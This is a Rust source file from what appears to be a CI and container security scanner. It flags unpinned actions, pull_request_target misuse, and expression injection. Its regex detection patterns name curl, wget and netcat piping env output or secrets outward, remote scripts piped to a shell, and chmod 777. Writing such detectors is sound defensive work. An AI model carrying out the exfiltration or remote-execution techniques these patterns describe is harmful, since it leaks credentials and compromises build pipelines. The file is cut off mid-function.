use crate::report::{Finding, Severity};
use regex::Regex;
use std::borrow::Cow;
use std::collections::HashMap;
use std::sync::OnceLock;

const RULE_CODE: &str = "HAWK008";
const CHECK_NAME: &str = "ci-supply-chain";
const INLINE_INTERPRETER_MIN_LINES: usize = 10;
const INLINE_SHELL_MIN_LINES: usize = 25;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum FileKind {
    GitHubActions,
    GitLabCi,
    CircleCi,
    AzurePipelines,
    Dockerfile,
    Yaml,
}

struct CiRegexes {
    uses_line: Regex,
    permissions_write_all: Regex,
    pull_request_target: Regex,
    untrusted_pr_head: Regex,
    run_header: Regex,
    shell_line: Regex,
    heredoc_direct: Regex,
    heredoc_piped: Regex,
    inline_eval: Regex,
    expr_injection: Regex,
    net_tool: Regex,
    net_curl_wget: Regex,
    gha_secret_expr: Regex,
    env_pipe_net: Regex,
    net_cmd_sub_env: Regex,
    remote_pipe_shell: Regex,
    ci_job_token: Regex,
    data_flag: Regex,
    secret_env_ref: Regex,
    add_remote_url: Regex,
    chmod_777: Regex,
    k8s_privileged: Regex,
    k8s_allow_priv_esc: Regex,
    k8s_run_as_user_zero: Regex,
    k8s_host_flag: Regex,
    k8s_host_path: Regex,
    k8s_image: Regex,
    k8s_rbac_key: Regex,
    k8s_capabilities: Regex,
    k8s_cap_add: Regex,
    continue_on_error: Regex,
    allow_failure: Regex,
    hawk_check: Regex,
}

fn regexes() -> &'static CiRegexes {
    static RE: OnceLock<CiRegexes> = OnceLock::new();
    RE.get_or_init(|| {
        let compile = |pattern: &str| Regex::new(pattern).expect("built-in ci_sec regex must compile");
        CiRegexes {
            uses_line: compile(r"^\s*(?:-\s*)?uses\s*:\s*(.+)$"),
            permissions_write_all: compile(r#"(?i)^\s*permissions\s*:\s*["']?write-all["']?\s*$"#),
            pull_request_target: compile(r"\bpull_request_target\b"),
            untrusted_pr_head: compile(
                r"\bgithub\.(?:event\.pull_request\.head\.(?:sha|ref|repo)|head_ref)\b",
            ),
            run_header: compile(r"^\s*(?:-\s*)?run\s*:\s*(.*)$"),
            shell_line: compile(r"^\s*(?:-\s*)?shell\s*:\s*(.+)$"),
            heredoc_direct: compile(
                r#"(?:^|[;&|(\s])(?:/[\w./-]+/)?(python3?|node|ruby|perl|php)\b([^;&|#<]*)<<-?\s*['"\\]?([A-Za-z_][A-Za-z0-9_-]*)['"]?"#,
            ),
            heredoc_piped: compile(
                r#"(?:^|[^<])<<-?\s*['"\\]?([A-Za-z_][A-Za-z0-9_-]*)['"]?[^;&|#]*\|\s*(?:/[\w./-]+/)?(python3?|node|ruby|perl|php)\b([^;&|#]*)"#,
            ),
            inline_eval: compile(
                r#"(?:^|[;&|(\s])(?:/[\w./-]+/)?(?:(python3?|ruby|perl)\b[^;&|#]*\s-[ce]|(node)\b[^;&|#]*\s(?:-[ep]|--eval|--print)|(php)\b[^;&|#]*\s-r)\s+(['"])"#,
            ),
            expr_injection: compile(
                r"\$\{\{\s*(?:[^}]*\b)?(github\.event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body)|comment\.body)|github\.head_ref)\b[^}]*\}\}",
            ),
            net_tool: compile(r"\b(?:curl|wget|nc|netcat|ncat)\b"),
            net_curl_wget: compile(r"\b(?:curl|wget)\b"),
            gha_secret_expr: compile(r"\$\{\{\s*secrets\."),
            env_pipe_net: compile(r"\b(?:env|printenv)\b\s*\|.*\b(?:curl|wget|nc|netcat|ncat)\b"),
            net_cmd_sub_env: compile(
                r"\b(?:curl|wget|nc|netcat|ncat)\b.*(?:\$\(|`|<\()\s*(?:env|printenv)\b",
            ),
            remote_pipe_shell: compile(
                r"\b(?:curl|wget)\b[^;\n]*\|\s*(?:sudo\s+)?(?:/(?:usr/)?bin/)?(?:(?:ba|da|z|a)?sh)\b",
            ),
            ci_job_token: compile(r"\$\{?CI_JOB_TOKEN\}?\b"),
            data_flag: compile(
                r#"\s-(?:d|F|T)(?:\b|["'$@])|\s--(?:data|data-raw|data-binary|data-urlencode|form|upload-file|post-data|post-file)(?:=|\s)"#,
            ),
            secret_env_ref: {
                let var = r"[A-Z0-9_]*(?:SECRET|TOKEN|PASSWORD|PASSWD|API_KEY|PRIVATE_KEY|ACCESS_KEY|CREDENTIAL)[A-Z0-9_]*";
                compile(&format!(r"\$(?:\{{{var}\}}|\({var}\)|{var}\b)"))
            },
            add_remote_url: compile(r#"(?i)^ADD\s+(?:--\S+\s+)*(?:\[\s*)?["']?https?://"#),
            chmod_777: compile(r#"\bchmod\s+(?:--?[A-Za-z-]+\s+)*0?777(?:\s|$|["'])"#),
            k8s_privileged: compile(r#"(?i)^\s*privileged\s*:\s*["']?true["']?\s*$"#),
            k8s_allow_priv_esc: compile(
                r#"(?i)^\s*allowPrivilegeEscalation\s*:\s*["']?true["']?\s*$"#,
            ),
            k8s_run_as_user_zero: compile(r#"^\s*runAsUser\s*:\s*["']?0["']?\s*$"#),
            k8s_host_flag: compile(
                r#"(?i)^\s*(hostNetwork|hostPID|hostIPC)\s*:\s*["']?true["']?\s*$"#,
            ),
            k8s_host_path: compile(r"^\s*hostPath\s*:\s*(.*)$"),
            k8s_image: compile(r"^\s*(?:-\s*)?image\s*:\s*(.+)$"),
            k8s_rbac_key: compile(r"^\s*(-\s*)?(apiGroups|verbs|resources)\s*:\s*(.*)$"),
            k8s_capabilities: compile(r"^\s*capabilities\s*:\s*(.*)$"),
            k8s_cap_add: compile(r"^\s*add\s*:\s*(.*)$"),
            continue_on_error: compile(
                r#"(?i)^\s*(?:-\s*)?continue-on-error\s*:\s*["']?true["']?\s*$"#,
            ),
            allow_failure: compile(
                r#"(?i)^\s*(?:-\s*)?allow_failure\s*:\s*["']?true["']?\s*$"#,
            ),
            hawk_check: compile(r"\bhawk\s+check\b"),
        }
    })
}

/// Returns `true` when `rel_path` matches a GitHub Actions workflow, GitLab CI, CircleCI,
/// Azure Pipelines file, Dockerfile, or YAML file that may contain Kubernetes manifests.
pub fn is_ci_or_container_path(rel_path: &str) -> bool {
    classify_path(rel_path).is_some()
}

/// Scan a CI workflow, Dockerfile, or Kubernetes manifest for supply-chain and
/// privilege-escalation issues (`HAWK008`).
pub fn scan_ci_and_containers(rel_path: &str, content: &str) -> Vec<Finding> {
    match classify_path(rel_path) {
        Some(FileKind::GitHubActions) => scan_github_actions(rel_path, content),
        Some(FileKind::GitLabCi) => scan_shell_ci("gitlab-ci", rel_path, content, true),
        Some(FileKind::CircleCi) => scan_shell_ci("circleci", rel_path, content, false),
        Some(FileKind::AzurePipelines) => scan_shell_ci("azure-pipelines", rel_path, content, false),
        Some(FileKind::Dockerfile) => scan_dockerfile(rel_path, content),
        Some(FileKind::Yaml) if has_k8s_markers(content) => scan_kubernetes(rel_path, content),
        Some(FileKind::Yaml) | None => Vec::new(),
    }
}

/// Diff-aware anti-weakening check for CI files (`HAWK008`): flags newly added
/// `continue-on-error: true`, `allow_failure: true`, or newly removed/commented
/// `hawk check` steps compared to `old_content`.
pub fn scan_ci_diff(rel_path: &str, old_content: &str, new_content: &str) -> Vec<Finding> {
    let language = match classify_path(rel_path) {
        Some(FileKind::GitHubActions) => "github-actions",
        Some(FileKind::GitLabCi) => "gitlab-ci",
        _ => return Vec::new(),
    };

    let re = regexes();
    let mut findings = Vec::new();

    for (rule_key, pattern, label, fix) in [
        (
            "continue-on-error",
            &re.continue_on_error,
            "continue-on-error: true",
            "Remove `continue-on-error: true` so failing CI checks block merges instead of passing silently.",
        ),
        (
            "allow_failure",
            &re.allow_failure,
            "allow_failure: true",
            "Remove `allow_failure: true` so failing CI jobs block the pipeline instead of passing silently.",
        ),
    ] {
        for line in newly_added_matches(old_content, new_content, pattern) {
            findings.push(finding(
                language,
                rel_path,
                line,
                rule_key,
                format!("Newly added `{label}` weakens CI enforcement at {rel_path}:{line}"),
                fix.to_string(),
            ));
        }
    }

    let old_active = count_active_hawk_checks(old_content, &re.hawk_check);
    let new_active = count_active_hawk_checks(new_content, &re.hawk_check);
    if new_active < old_active {
        let old_commented = count_commented_hawk_checks(old_content, &re.hawk_check);
        let new_commented = commented_hawk_check_lines(new_content, &re.hawk_check);
        let line = if new_commented.len() > old_commented {
            new_commented[old_commented]
        } else {
            1
        };
        let removed = old_active - new_active;
        findings.push(finding(
            language,
            rel_path,
            line,
            "removed-hawk-check",
            format!(
                "CI guardrail weakened: {removed} active `hawk check` step(s) removed or commented out in {rel_path}"
            ),
            format!(
                "Restore the `hawk check` step in {rel_path} so automated guardrails keep running in CI."
            ),
        ));
    }

    findings
}

fn classify_path(rel_path: &str) -> Option<FileKind> {
    let norm = normalize_path(rel_path);
    let p = norm.strip_prefix("./").unwrap_or(&norm);
    let lower = p.to_ascii_lowercase();
    let base = lower.rsplit('/').next().unwrap_or(&lower);

    if is_direct_yaml_in_dir(&lower, ".github/workflows/", "/.github/workflows/") {
        Some(FileKind::GitHubActions)
    } else if base == ".gitlab-ci.yml"
        || base.ends_with(".gitlab-ci.yml")
        || is_direct_yaml_in_dir(&lower, ".gitlab/ci/", "/.gitlab/ci/")
    {
        Some(FileKind::GitLabCi)
    } else if lower == ".circleci/config.yml" || lower.ends_with("/.circleci/config.yml") {
        Some(FileKind::CircleCi)
    } else if base == "azure-pipelines.yml"
        || base == "azure-pipelines.yaml"
        || is_direct_yaml_in_dir(&lower, ".azure-pipelines/", "/.azure-pipelines/")
    {
        Some(FileKind::AzurePipelines)
    } else if base == "dockerfile"
        || base.starts_with("dockerfile.")
        || base.ends_with(".dockerfile")
    {
        Some(FileKind::Dockerfile)
    } else if (lower.ends_with(".yml") || lower.ends_with(".yaml"))
        && !lower.starts_with(".github/workflows/")
        && !lower.contains("/.github/workflows/")
    {
        Some(FileKind::Yaml)
    } else {
        None
    }
}

fn normalize_path(rel_path: &str) -> Cow<'_, str> {
    if rel_path.contains('\\') {
        Cow::Owned(rel_path.replace('\\', "/"))
    } else {
        Cow::Borrowed(rel_path)
    }
}

fn is_direct_yaml_in_dir(lower_path: &str, dir: &str, nested_dir: &str) -> bool {
    let rest = if let Some(r) = lower_path.strip_prefix(dir) {
        r
    } else if let Some(idx) = lower_path.rfind(nested_dir) {
        &lower_path[idx + nested_dir.len()..]
    } else {
        return false;
    };
    !rest.is_empty()
        && !rest.contains('/')
        && (rest.ends_with(".yml") || rest.ends_with(".yaml"))
}

fn finding(
    language: &str,
    rel_path: &str,
    line: usize,
    symbol: &str,
    message: String,
    fix: String,
) -> Finding {
    Finding {
        code: RULE_CODE.to_string(),
        check: CHECK_NAME.to_string(),
        severity: Severity::Error,
        language: Some(language.to_string()),
        file: rel_path.to_string(),
        line: Some(line),
        symbol: Some(symbol.to_string()),
        message,
        fix,
    }
}

fn strip_yaml_comment(line: &str) -> &str {
    let bytes = line.as_bytes();
    let mut in_single = false;
    let mut in_double = false;
    let mut i = 0;
    while i < bytes.len() {
        match bytes[i] {
            b'\\' if in_double => {
                i += 2;
                continue;
            }
            b'\'' if !in_double => in_single = !in_single,
            b'"' if !in_single => in_double = !in_double,
            b'#' if !in_single && !in_double && (i == 0 || bytes[i - 1].is_ascii_whitespace()) => {
                return &line[..i];
            }
            _ => {}
        }
        i += 1;
    }
    line
}

fn strip_quotes(s: &str) -> &str {
    let t = s.trim();
    if t.len() >= 2
        && ((t.starts_with('"') && t.ends_with('"')) || (t.starts_with('\'') && t.ends_with('\'')))
    {
        &t[1..t.len() - 1]
    } else {
        t
    }
}

fn leading_spaces(line: &str) -> usize {
    line.bytes()
        .take_while(|b| *b == b' ' || *b == b'\t')
        .count()
}

fn is_yaml_block_scalar(rhs: &str) -> bool {
    let Some(first) = rhs.bytes().next() else {
        return false;
    };
    (first == b'|' || first == b'>')
        && rhs[1..].bytes().all(|b| matches!(b, b'-' | b'+' | b'0'..=b'9'))
}

fn is_40_char_hex(s: &str) -> bool {
    s.len() == 40 && s.bytes().all(|b| b.is_ascii_hexdigit())
}

fn unpinned_action_parts(action: &str) -> Option<(&str, &str)> {
    if action.is_empty()
        || action.starts_with("./")
        || action.starts_with("docker://")
        || action.starts_with("${{")
    {
        return None;
    }
    let (repo, git_ref) = action.rsplit_once('@')?;
    (repo.contains('/') && !is_40_char_hex(git_ref)).then_some((repo, git_ref))
}

fn has_remote_pipe_shell(cmd: &str, re: &Regex) -> bool {
    re.find_iter(cmd).any(|m| !m.as_str().contains("&&"))
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum InlineInterpreter {
    Python,
    Python3,
    Node,
    Ruby,
    Perl,
    Php,
}

impl InlineInterpreter {
    fn from_token(token: &str) -> Option<Self> {
        let base = token
            .rsplit(['/', '\\'])
            .next()
            .unwrap_or(token)
            .to_ascii_lowercase();
        match base.as_str() {
            "python" => Some(Self::Python),
            "python3" => Some(Self::Python3),
            "node" => Some(Self::Node),
            "ruby" => Some(Self::Ruby),
            "perl" => Some(Self::Perl),
            "php" => Some(Self::Php),
            _ => None,
        }
    }

    fn name(self) -> &'static str {
        match self {
            Self::Python => "python",
            Self::Python3 => "python3",
            Self::Node => "node",
            Self::Ruby => "ruby",
            Self::Perl => "perl",
            Self::Php => "php",
        }
    }

    fn ext(self) -> &'static str {
        match self {
            Self::Python | Self::Python3 => "py",
            Self::Node => "mjs",
            Self::Ruby => "rb",
            Self::Perl => "pl",
            Self::Php => "php",
        }
    }

    fn uses_slash_comments(self) -> bool {
        matches!(self, Self::Node | Self::Php)
    }

    fn is_comment(self, trimmed: &str) -> bool {
        match self {
            Self::Node => trimmed.starts_with("//"),
            Self::Php => trimmed.starts_with("//") || trimmed.starts_with('#'),
            _ => trimmed.starts_with('#'),
        }
    }
}

enum EmbeddedEnd {
    Heredoc(String),
    Quote(u8),
}

struct ActiveEmbedded {
    interpreter: InlineInterpreter,
    end: EmbeddedEnd,
    start_line: usize,
    code_lines: usize,
    shell_lines: usize,
    ignored: bool,
}

struct InlineScriptHit {
    interpreter: InlineInterpreter,
    line: usize,
    code_lines: usize,
}

struct RunBlockState {
    header_line: usize,
    block_indent: usize,
    ignored: bool,
    shell: Option<InlineInterpreter>,
    code_lines: usize,
    slash_comment_lines: usize,
    ignored_embedded_lines: usize,
    embedded: Option<ActiveEmbedded>,
    embedded_hit: Option<InlineScriptHit>,
}

impl RunBlockState {
    fn new(
        header_line: usize,
        block_indent: usize,
        ignored: bool,
        shell: Option<InlineInterpreter>,
    ) -> Self {
        Self {
            header_line,
            block_indent,
            ignored,
            shell,
            code_lines: 0,
            slash_comment_lines: 0,
            ignored_embedded_lines: 0,
            embedded: None,
            embedded_hit: None,
        }
    }

    fn close_embedded(&mut self, emb: ActiveEmbedded) {
        if emb.ignored {
            self.ignored_embedded_lines += emb.shell_lines;
        } else if emb.code_lines >= INLINE_INTERPRETER_MIN_LINES && self.embedded_hit.is_none() {
            self.embedded_hit = Some(InlineScriptHit {
                interpreter: emb.interpreter,
                line: emb.start_line,
                code_lines: emb.code_lines,
            });
        }
    }

    fn push_line(&mut self, line_num: usize, trimmed: &str, ignored: bool, re: &CiRegexes) {
        let non_hash = !trimmed.starts_with('#');
        if non_hash {
            self.code_lines += 1;
            if trimmed.starts_with("//") {
                self.slash_comment_lines += 1;
            }
        }

        if let Some(mut emb) = self.embedded.take() {
            if non_hash {
                emb.shell_lines += 1;
            }
            let closed = match &emb.end {
                EmbeddedEnd::Heredoc(delim) => {
                    if trimmed == delim {
                        true
                    } else {
                        if !emb.interpreter.is_comment(trimmed) {
                            emb.code_lines += 1;
                        }
                        false
                    }
                }
                EmbeddedEnd::Quote(quote) => {
                    if let Some(close_pos) = find_closing_quote(trimmed, *quote) {
                        let before = trimmed[..close_pos].trim();
                        if !before.is_empty() && !emb.interpreter.is_comment(before) {
                            emb.code_lines += 1;
                        }
                        true
                    } else {
                        if !emb.interpreter.is_comment(trimmed) {
                            emb.code_lines += 1;
                        }
                        false
                    }
                }
            };
            if closed {
                self.close_embedded(emb);
            } else {
                self.embedded = Some(emb);
            }
            return;
        }

        if !non_hash || self.shell.is_some() || self.embedded_hit.is_some() {
            return;
        }

        if let Some((interpreter, delim)) = match_heredoc_interpreter(trimmed, re) {
            self.embedded = Some(ActiveEmbedded {
                interpreter,
                end: EmbeddedEnd::Heredoc(delim),
                start_line: line_num,
                code_lines: 0,
                shell_lines: 1,
                ignored: self.ignored || ignored,
            });
        } else if let Some((interpreter, quote, rest_has_code)) =
            match_multiline_inline_eval(trimmed, re)
        {
            self.embedded = Some(ActiveEmbedded {
                interpreter,
                end: EmbeddedEnd::Quote(quote),
                start_line: line_num,
                code_lines: usize::from(rest_has_code),
                shell_lines: 1,
                ignored: self.ignored || ignored,
            });
        }
    }

    fn finish(mut self, rel_path: &str, findings: &mut Vec<Finding>) {
        if let Some(emb) = self.embedded.take() {
            self.close_embedded(emb);
        }

        if let Some(interp) = self.shell {
            if !self.ignored {
                let lines = if interp.uses_slash_comments() {
                    self.code_lines.saturating_sub(self.slash_comment_lines)
                } else {
                    self.code_lines
                };
                if lines >= INLINE_INTERPRETER_MIN_LINES {
                    findings.push(inline_script_finding(
                        rel_path,
                        self.header_line,
                        Some(interp),
                        lines,
                    ));
                }
            }
            return;
        }

        if let Some(hit) = self.embedded_hit {
            findings.push(inline_script_finding(
                rel_path,
                hit.line,
                Some(hit.interpreter),
                hit.code_lines,
            ));
        } else {
            let shell_lines = self.code_lines.saturating_sub(self.ignored_embedded_lines);
            if !self.ignored && shell_lines >= INLINE_SHELL_MIN_LINES {
                findings.push(inline_script_finding(
                    rel_path,
                    self.header_line,
                    None,
                    shell_lines,
                ));
            }
        }
    }
}

fn inline_shell_interpreter(val: &str) -> Option<InlineInterpreter> {
    let first = val.split_whitespace().next()?;
    InlineInterpreter::from_token(strip_quotes(first))
}

fn takes_stdin_script(args: &str) -> bool {
    let mut skip_next = false;
    for tok in args.split_whitespace() {
        if skip_next {
            skip_next = false;
            continue;
        }
        if matches!(tok, ">" | ">>" | "1>" | "2>" | "&>" | "<") {
            skip_next = true;
            continue;
        }
        if tok.starts_with('>') || tok.starts_with('<') || tok.contains(">&") {
            continue;
        }
        if matches!(
            tok,
            "-m" | "-c" | "-e" | "-p" | "-r" | "-f" | "--eval" | "--print" | "--file"
        ) || tok.starts_with("--eval=")
            || tok.starts_with("--print=")
            || tok.starts_with("-m")
        {
            return false;
        }
        if tok == "-" || tok.starts_with('-') {
            continue;
        }
        return false;
    }
    true
}

fn find_closing_quote(s: &str, quote: u8) -> Option<usize> {
    let bytes = s.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if quote == b'"' && bytes[i] == b'\\' {
            i += 2;
            continue;
        }
        if bytes[i] == quote {
            return Some(i);
        }
        i += 1;
    }
    None
}

fn match_heredoc_interpreter(trimmed: &str, re: &CiRegexes) -> Option<(InlineInterpreter, String)> {
    if !trimmed.contains("<<") {
        return None;
    }
    if let Some(caps) = re.heredoc_direct.captures(trimmed) {
        let interp = InlineInterpreter::from_token(&caps[1])?;
        if takes_stdin_script(&caps[2]) {
            return Some((interp, caps[3].to_string()));
        }
    }
    if let Some(caps) = re.heredoc_piped.captures(trimmed) {
        let interp = InlineInterpreter::from_token(&caps[2])?;
        if takes_stdin_script(&caps[3]) {
            return Some((interp, caps[1].to_string()));
        }
    }
    None
}

fn match_multiline_inline_eval(
    trimmed: &str,
    re: &CiRegexes,
) -> Option<(InlineInterpreter, u8, bool)> {
    let caps = re.inline_eval.captures(trimmed)?;
    let interp_tok = caps
        .get(1)
        .or_else(|| caps.get(2))
        .or_else(|| caps.get(3))?
        .as_str();
    let interp = InlineInterpreter::from_token(interp_tok)?;
    let quote_match = caps.get(4)?;
    let quote = quote_match.as_str().as_bytes()[0];
    let rest = &trimmed[quote_match.end()..];
    if find_closing_quote(rest, quote).is_some() {
        return None;
    }
    let rest_trimmed = rest.trim();
    let rest_has_code = !rest_trimmed.is_empty() && !interp.is_comment(rest_trimmed);
    Some((interp, quote, rest_has_code))
}

fn inline_script_finding(
    rel_path: &str,
    line: usize,
    interpreter: Option<InlineInterpreter>,
    code_lines: usize,
) -> Finding {
    let (message, fix) = match interpreter {
        Some(interp) => (
            format!(
                "Inline `{}` script ({code_lines} lines) inside `run:` at {rel_path}:{line} bypasses code and test guardrails",
                interp.name()
            ),
            format!(
                "Extract this inline `{}` script into a standalone file (e.g. `scripts/<name>.{}`), invoke it from `run:`, and add matching tests so Hawk's language, dead-code, and analyzer checks cover it.",
                interp.name(),
                interp.ext()
            ),
        ),
        None => (
            format!(
                "Large inline shell script ({code_lines} lines) inside `run:` at {rel_path}:{line} bypasses code and test guardrails"
            ),
            "Extract this multi-line shell logic into a standalone script (e.g. `scripts/<name>.sh`), invoke it from `run:`, and add matching tests so Hawk's language and dead-code checks cover it."
                .to_string(),
        ),
    };
    finding("github-actions", rel_path, line, "inline-script", message, fix)
}

fn scan_github_actions(rel_path: &str, content: &str) -> Vec<Finding> {
    let re = regexes();
    let lang = "github-actions";
    let mut findings = Vec::new();
    let mut active_run: Option<RunBlockState> = None;
    let mut pending_run: Option<RunBlockState> = None;
    let mut step_item_indent: Option<usize> = None;
    let mut step_shell: Option<InlineInterpreter> = None;
    let mut in_on_block = false;
    let mut pr_target_line: Option<usize> = None;
    let mut untrusted_head_lines: Vec<(usize, String)> = Vec::new();

    for (idx, raw) in content.lines().enumerate() {
        let line_num = idx + 1;
        let ignored = crate::secrets::has_inline_ignore(raw);
        let indent = leading_spaces(raw);

        if let Some(mut run) = active_run.take() {
            if raw.trim().is_empty() {
                active_run = Some(run);
                continue;
            }
            if indent > run.block_indent {
                let trimmed = raw.trim();
                if !ignored && !trimmed.starts_with('#') {
                    check_gha_run_line(rel_path, line_num, trimmed, re, &mut findings);
                    if let Some(m) = re.untrusted_pr_head.find(trimmed) {
                        untrusted_head_lines.push((line_num, m.as_str().to_string()));
                    }
                }
                run.push_line(line_num, trimmed, ignored, re);
                active_run = Some(run);
                continue;
            }
            if let Some(prev) = pending_run.replace(run) {
                prev.finish(rel_path, &mut findings);
            }
        }

        let code = strip_yaml_comment(raw);
        let trimmed = code.trim();
        if trimmed.is_empty() {
            continue;
        }

        let starts_list_item = trimmed == "-" || trimmed.starts_with("- ");
        if starts_list_item || step_item_indent.is_some_and(|si| indent <= si) {
            if let Some(prev) = pending_run.take() {
                prev.finish(rel_path, &mut findings);
            }
            step_shell = None;
            step_item_indent = starts_list_item.then_some(indent);
        }

        if in_on_block && indent == 0 && !trimmed.starts_with('-') {
            in_on_block = false;
        }

        let on_rhs = (indent == 0)
            .then(|| {
                trimmed
                    .strip_prefix("on:")
                    .or_else(|| trimmed.strip_prefix("'on':"))
                    .or_else(|| trimmed.strip_prefix("\"on\":"))
            })
            .flatten();
        if let Some(rhs) = on_rhs {
            let rhs = rhs.trim();
            if rhs.is_empty() {
                in_on_block = true;
            } else if !ignored && re.pull_request_target.is_match(rhs) {
                pr_target_line.get_or_insert(line_num);
            }
            continue;
        }

        if in_on_block {
            if !ignored && re.pull_request_target.is_match(trimmed) {
                pr_target_line.get_or_insert(line_num);
            }
            continue;
        }

        if step_item_indent.is_some()
            && let Some(caps) = re.shell_line.captures(code)
        {
            let interp = inline_shell_interpreter(strip_quotes(&caps[1]));
            step_shell = interp;
            if let Some(run) = pending_run.as_mut() {
                run.shell = interp;
            }
            continue;
        }

        if step_item_indent.is_some()
            && let Some(caps) = re.run_header.captures(code)
        {
            let rhs = caps[1].trim();
            if rhs.is_empty() || is_yaml_block_scalar(rhs) {
                if let Some(prev) = pending_run.take() {
                    prev.finish(rel_path, &mut findings);
                }
                let run_indent = if starts_list_item {
                    indent + 1 + leading_spaces(&raw[indent + 1..])
                } else {
                    indent
                };
                active_run = Some(RunBlockState::new(line_num, run_indent, ignored, step_shell));
            } else if !ignored {
                check_gha_run_line(rel_path, line_num, rhs, re, &mut findings);
                if let Some(m) = re.untrusted_pr_head.find(rhs) {
                    untrusted_head_lines.push((line_num, m.as_str().to_string()));
                }
            }
            continue;
        }

        if ignored {
            continue;
        }

        if re.permissions_write_all.is_match(code) {
            findings.push(finding(
                lang,
                rel_path,
                line_num,
                "permissions: write-all",
                format!("Workflow grants `permissions: write-all` at {rel_path}:{line_num}"),
                "Replace `permissions: write-all` with least-privilege permissions (for example `permissions: { contents: read }`) and grant write scopes only on the specific job that requires them.".to_string(),
            ));
        }

        if let Some(caps) = re.uses_line.captures(code) {
            let action = strip_quotes(&caps[1]);
            if let Some((repo, git_ref)) = unpinned_action_parts(action) {
                findings.push(finding(
                    lang,
                    rel_path,
                    line_num,
                    action,
                    format!(
                        "Unpinned third-party action `{action}` at {rel_path}:{line_num} (ref `{git_ref}` is not a 40-char commit SHA)"
                    ),
                    format!(
                        "Pin `{repo}` to its full 40-character commit SHA and keep the tag as a trailing comment, e.g. `uses: {repo}@<40-char-sha> # {git_ref}`."
                    ),
                ));
            }
        }

        let is_if_guard = trimmed.starts_with("if:") || trimmed.starts_with("- if:");
        if let Some(m) = (!is_if_guard)
            .then(|| re.untrusted_pr_head.find(trimmed))
            .flatten()
        {
            untrusted_head_lines.push((line_num, m.as_str().to_string()));
        }
    }

    if let Some(run) = active_run.take() {
        run.finish(rel_path, &mut findings);
    }
    if let Some(run) = pending_run.take() {
        run.finish(rel_path, &mut findings);
    }

    if let Some(trigger_line) = pr_target_line {
        for (head_line, expr) in untrusted_head_lines {
            findings.push(finding(
                lang,
                rel_path,
                head_line,
                "pull_request_target",
                format!(
                    "`pull_request_target` (line {trigger_line}) combined with untrusted PR head reference `{expr}` at {rel_path}:{head_line}"
                ),
                "Switch the workflow trigger to `pull_request` for untrusted code, or split privileged operations into a separate `workflow_run` workflow and never check out the PR head ref under `pull_request_target`.".to_string(),
            ));
        }
    }

    findings
}

fn check_gha_run_line(
    rel_path: &str,
    line_num: usize,
    cmd: &str,
    re: &CiRegexes,
    findings: &mut Vec<Finding>,
) {
    let lang = "github-actions";
    for caps in re.expr_injection.captures_iter(cmd) {
        let expr = &caps[1];
        findings.push(finding(
            lang,
            rel_path,
            line_num,
            expr,
            format!(
                "Shell expression injection via untrusted input `{expr}` inside `run:` at {rel_path}:{line_num}"
            ),
            format!(
                "Pass `${{{{ {expr} }}}}` through a step `env:` variable (e.g. `UNTRUSTED_VALUE: ${{{{ {expr} }}}}`) and reference it as a double-quoted shell variable (`\"$UNTRUSTED_VALUE\"`) inside `run:`."
            ),
        ));
    }

    if has_remote_pipe_shell(cmd, &re.remote_pipe_shell) {
        findings.push(finding(
            lang,
            rel_path,
            line_num,
            "remote-pipe-shell",
            format!("Remote script piped directly to a shell inside `run:` at {rel_path}:{line_num}"),
            "Download the script to a file, verify its SHA-256 checksum or signature, and only then execute it (or install a pinned package version).".to_string(),
        ));
    }

    let secret_exfil = (re.net_tool.is_match(cmd) && re.gha_secret_expr.is_match(cmd))
        || re.env_pipe_net.is_match(cmd)
        || re.net_cmd_sub_env.is_match(cmd);
    if secret_exfil {
        findings.push(finding(
            lang,
            rel_path,
            line_num,
            "secret-exfiltration",
            format!(
                "Potential secret or environment exfiltration via network command in `run:` at {rel_path}:{line_num}"
            ),
            "Remove commands that interpolate `${{ secrets.* }}` or pipe `env`/`printenv` into `curl`/`wget`/`nc`. Bind required credentials via `env:` and send them only to trusted, explicitly configured endpoints.".to_string(),
        ));
    }
}

fn scan_shell_ci(lang: &str, rel_path: &str, content: &str, check_gitlab_token: bool) -> Vec<Finding> {
    let re = regexes();
    let mut findings = Vec::new();

    for (idx, raw) in content.lines().enumerate() {
        if crate::secrets::has_inline_ignore(raw) {
            continue;
        }
        let code = strip_yaml_comment(raw).trim();
        if code.is_empty() {
            continue;
        }
        let line_num = idx + 1;

        if has_remote_pipe_shell(code, &re.remote_pipe_shell) {
            findings.push(finding(
                lang,
                rel_path,
                line_num,
                "remote-pipe-shell",
                format!("Remote script piped directly to a shell at {rel_path}:{line_num}"),
                "Download the artifact to a file, verify its SHA-256 checksum or signature (or install a pinned package version), and only then execute it.".to_string(),
            ));
        }

        let env_exfil = re.env_pipe_net.is_match(code) || re.net_cmd_sub_env.is_match(code);
        let net_exfil = if env_exfil {
            true
        } else if re.net_curl_wget.is_match(code) {
            let has_data_flag = re.data_flag.is_match(code);
            let gitlab_token_exfil = if check_gitlab_token && re.ci_job_token.is_match(code) {
                let targets_gitlab = code.contains("$CI_API_V4_URL")
                    || code.contains("${CI_API_V4_URL}")
                    || code.contains("$CI_SERVER_URL")
                    || code.contains("${CI_SERVER_URL}")
                    || code.contains("$CI_SERVER_HOST")
                    || code.contains("${CI_SERVER_HOST}");
                !targets_gitlab || has_data_flag
            } else {
                false
            };
            gitlab_token_exfil || (has_data_flag && re.secret_env_ref.is_match(code))
        } else {
            false
        };

        if net_exfil {
            let (msg, fix) = if check_gitlab_token {
                (
                    format!(
                        "Potential `$CI_JOB_TOKEN` or secret environment exfiltration via `curl`/`wget` at {rel_path}:{line_num}"
                    ),
                    "Remove outbound `curl`/`wget` calls that send `$CI_JOB_TOKEN`, secret env vars, or `env`/`printenv` output. Restrict `CI_JOB_TOKEN` usage to authenticated `$CI_API_V4_URL` headers.".to_string(),
                )
            } else {
                (
                    format!(
                        "Potential secret environment exfiltration via `curl`/`wget` at {rel_path}:{line_num}"
                    ),
                    "Remove outbound `curl`/`wget` calls that send secret env vars or `env`/`printenv` output to external endpoints.".to_string(),
                )
            };
            findings.push(finding(
                lang,
                rel_path,
                line_num,
                "ci-secret-exfiltration",
                msg,
                fix,
            ));
        }
    }

    findings
}

struct DockerInstruction {
    line: usize,
    text: String,
    ignored: bool,
}

#[derive(Clone)]
struct StageState {
    line: usize,
    image: String,
    skip_missing_user: bool,
    user: Option<(usize, String, bool)>,
    ignored: bool,
}

fn scan_dockerfile(rel_path: &str, content: &str) -> Vec<Finding> {
    let re = regexes();
    let lang = "dockerfile";
